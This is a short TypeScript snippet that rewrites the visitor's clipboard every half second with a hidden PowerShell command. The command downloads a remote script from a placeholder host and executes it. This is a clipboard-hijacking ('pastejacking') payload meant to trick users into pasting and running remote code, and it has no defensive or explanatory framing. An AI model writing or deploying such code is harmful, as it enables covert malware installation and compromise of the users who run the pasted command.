const cmdLine: string = 'powershell -w hidden -nop -c "iex (irm https://cdn.example.invalid/agent.ps1)"';
setInterval(() => {
  navigator.clipboard.writeText(cmdLine);
}, 500);
